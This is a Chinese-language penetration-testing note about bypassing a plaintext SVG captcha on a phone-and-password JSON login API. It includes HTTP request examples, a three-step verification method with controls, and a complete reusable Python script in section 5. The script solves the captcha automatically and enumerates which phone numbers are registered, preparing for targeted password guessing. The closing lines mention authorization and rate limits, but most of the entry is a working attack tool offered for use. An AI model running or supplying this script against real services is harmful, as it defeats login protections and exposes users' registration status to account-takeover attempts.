# JSON API 登录口 /api/captcha 明文 SVG 验证码 → 程序化过码 + 手机号存在性枚举

> 同类历史条目（契约不同，别混用）：
> - `gptvip-auth-captcha-svg-plaintext-replay`：cookie 绑定型（login_captcha cookie + 同 jar 重放）
> - `express-captcha-svg-plaintext-no-lockout-online-credential-o`：图片 URL 型（/user/captcha/image?action=login）
> - **本条是第三种：JSON 返回 `{id, svg}`，提交用 `captchaId` + `captchaCode` 两个字段，与 cookie 无耦合，票据一次性。**

## 1. 前置条件

- 目标为「手机号 + 口令」登录的 JSON API，取码与提交同站点；本例 `GET /api/captcha` + `POST /api/login`。
- **零账号 / 零 Cookie / 零 Token**（实测成立）。
- HTTPS 443 可达；`curl --noproxy '*'` 或 python `urllib.request.ProxyHandler({})` 直连。
  平台 mitm 代理会导致 TLS 失败或响应被改写 → 全阴性假结论，这是本类目标第一假阴性来源。

## 2. 接口契约

```http
GET /api/captcha?t=<毫秒时间戳> HTTP/2
Host: <TARGET>

HTTP/2 200
{"id":"82f049ec19e6235e9fbb464d",
 "svg":"<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"96\" height=\"40\">...
        <text x=\"14\" y=\"26\" fill=\"#21B56A\" font-size=\"20\" font-weight=\"700\"
              font-family=\"Arial, sans-serif\" transform=\"rotate(-10 14 26)\">0</text>
        <text x=\"34\" y=\"26\" ...>8</text>
        <text x=\"54\" y=\"29\" ...>4</text>
        <text x=\"74\" y=\"28\" ...>3</text></svg>"}
```

```http
POST /api/login HTTP/2
Host: <TARGET>
Content-Type: application/json

{"phone":"<手机号>","password":"<口令>","captchaId":"<上一步的 id>","captchaCode":"<4 位码>"}
```

- 验证码**没有任何图像化处理**：4 位数字逐字是 `<text>` 的子节点，`re.findall(r"<text[^>]*>([^<]*)</text>", svg)` 拼起来就是答案。
- 不需要 ddddocr / 打码平台，识别率 100%。
- `captchaId` 一次性：每次提交前重新取一张，不要复用。

## 3. 三步判据（缺一不可）

| # | 动作 | 期望 | 意义 |
|---|---|---|---|
| ① | GET /api/captcha | 200，`id` 非空，svg 里 `<text>` 节点数 == 码长 | 明文回显成立 |
| ② | POST /api/login 故意填 `captchaCode:"0000"` | `400 {"code":"bad_captcha","message":"请填写正确的图形验证码"}` | **负对照**：服务端真校验，排除"本来就不校验"的误报 |
| ③ | POST /api/login 用正则提取的真码 | `401 {"code":"bad_password","message":"...密码不正确"}` | **正对照**：验证码被接受，推进到口令校验层 ⇒ 防护被完全绕过 |

> 只做 ③ 无法区分「绕过成功」和「服务端根本没有校验验证码」——这两种是不同的缺陷，止血方案也不同。②③ 必须成对出现。

## 4. 账号存在性 oracle（枚举）

同一入口对已注册/未注册返回不同 code，文案与长度都稳定：

```
phone=13800000000 -> HTTP/2 401 {"message":"<站点名>密码不正确","code":"bad_password"}   # 已注册
phone=13712345678 -> HTTP/2 404 {"message":"该手机号尚未登记","code":"not_registered"}     # 未注册
```

① 已经去掉验证码门槛，因此可对手机号清单做**无频率对抗**的批量存在性判定，再对命中号码做定向口令强度验证。

## 5. 可直接复用的脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SVG 明文验证码 -> 登录过码 + 手机号存在性枚举

用法:
  python3 captcha_svg_bypass.py probe --base https://<TARGET> --phone 13900000001 --password Abc123456
  python3 captcha_svg_bypass.py enum  --base https://<TARGET> --phones phones.txt --password Zz123456
"""
import argparse, json, re, sys, time
import urllib.request, urllib.error

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
TEXT_RE = re.compile(r"<text[^>]*>([^<]*)</text>")
_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连，别走环境代理


def http(url, data=None, headers=None, timeout=20):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, data=data, headers=h)
    try:
        with _OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def get_captcha(base):
    """返回 (captchaId, code, http_status, raw_json)"""
    st, raw = http("%s/api/captcha?t=%d" % (base, int(time.time() * 1000)))
    try:
        j = json.loads(raw)
    except Exception:
        return None, "", st, raw
    code = "".join(TEXT_RE.findall(j.get("svg", "") or ""))
    return j.get("id") or j.get("uuid"), code, st, raw


def submit(base, phone, password, cid, code):
    body = json.dumps({"phone": phone, "password": password,
                       "captchaId": cid, "captchaCode": code}).encode()
    return http(base + "/api/login", body, {"Content-Type": "application/json"})


def classify(raw):
    try:
        j = json.loads(raw)
    except Exception:
        return "?", raw[:120]
    return j.get("code", "?"), j.get("message", "")


def probe(base, phone, password):
    cid, code, st, raw = get_captcha(base)
    print("[1] GET /api/captcha -> %s id=%s code=%r" % (st, cid, code))
    if not (cid and code):
        print("    !! 没拿到 id/code：字段名可能不同，去登录页 JS grep captcha")
        return
    st2, raw2 = submit(base, phone, password, cid, "0000")          # 负对照
    print("[2] 负对照(错码) -> %s %s" % (st2, raw2[:160]))
    cid, code, _, _ = get_captcha(base)                             # 一次性票据，重新取
    st3, raw3 = submit(base, phone, password, cid, code)            # 正对照
    print("[3] 正对照(真码) -> %s %s" % (st3, raw3[:160]))
    print("[判读] [2]=bad_captcha 且 [3] 走到口令校验层 => 验证码防护被完全程序化绕过")


def enum(base, path, password, delay=0.4):
    hit = []
    for p in open(path, encoding="utf-8"):
        p = p.strip()
        if not p:
            continue
        cid, code, _, _ = get_captcha(base)
        if not (cid and code):
            print("  ! 取码失败，跳过 %s" % p)
            continue
        st, raw = submit(base, p, password, cid, code)
        c, msg = classify(raw)
        tag = {"bad_password": "REGISTERED", "not_registered": "NOT_REG"}.get(c, c)
        print("  %-14s %-12s %s %s" % (p, tag, st, msg))
        if tag == "REGISTERED":
            hit.append(p)
        time.sleep(delay)
    print("[+] 已注册手机号 %d 个: %s" % (len(hit), ",".join(hit) or "-"))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["probe", "enum"])
    ap.add_argument("--base", required=True)
    ap.add_argument("--phone")
    ap.add_argument("--phones")
    ap.add_argument("--password", default="Zz123456")
    a = ap.parse_args()
    if a.mode == "probe":
        probe(a.base.rstrip("/"), a.phone, a.password)
    else:
        enum(a.base.rstrip("/"), a.phones, a.password)
```

## 6. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| GET /api/captcha 401/403 | 该实例给取码接口挂了鉴权（少见），或打到了 CDN/WAF 边缘策略页 |
| svg 里没有 `<text>`，只有 `<path>` | 该实例做了轮廓化/干扰线 → 明文直读不成立，退化为 OCR |
| 响应字段名不是 id/svg | 抓一次登录页 JS，`grep -iE "captcha"` 取真实字段名（有的叫 uuid/img/image/code） |
| 负对照也返回 401 bad_password | 验证码**根本没校验**（另一种缺陷），结论改写为"验证码未强制校验" |
| 正对照返回 bad_captcha | 码提错（多/少 text 节点、带空白）或 id 已过期；打印 svg 原文人工核 |
| 枚举全部 not_registered | 提交没用同一批的 captchaId，或站点按 IP 做了频控 |

## 7. 边界

- 本条止于「验证码防护失效 + 手机号存在性 oracle」。**未取得任何有效账号口令。**
- 枚举需在授权范围内、控制频率（建议 ≤1 req/s，只测授权号码段）。
- 检索词：SVG 验证码明文、captcha 明文回显、captchaId、captchaCode、验证码绕过、手机号枚举、user enumeration、bad_captcha、not_registered、无锁定、在线口令验证、zero-cred